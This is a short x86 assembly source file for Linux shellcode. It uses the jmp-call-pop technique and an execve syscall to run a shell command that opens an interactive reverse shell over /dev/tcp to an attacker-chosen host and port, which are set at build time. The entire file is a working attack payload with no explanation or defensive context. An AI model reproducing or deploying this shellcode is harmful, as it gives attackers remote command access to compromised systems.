BITS 32

; EAX=0xB   execve(
; EBX=          const char *filename,
; ECX=          const char *const *argv,
; EDX=          const char *const *envp
; int 0x80  );

; EAX=0x1   exit(
; EBX=          int error_code
; int 0x80  );

; set LHOST, LPORT on make

%ifndef LHOST
    %define LHOST "127.0.0.1"
%endif
%ifndef LPORT
    %define LPORT "9001"
%endif

section .text
    global _start

_start:
    jmp short execute_prepare

execute:
    xor eax, eax
    pop ebx

    push eax
    lea ecx, [ebx + 11]
    push ecx
    lea ecx, [ebx + 8]
    push ecx
    push ebx
    mov ecx, esp
    mov edx, eax
    mov eax, 0xB
    int 0x80

    mov ebx, 0x0
    mov eax, 0x1
    int 0x80

execute_prepare:
    call execute
    db "/bin/sh", 0
    db "-c", 0
    db "/bin/sh -i >& /dev/tcp/", LHOST,"/", LPORT," 0>&1", 0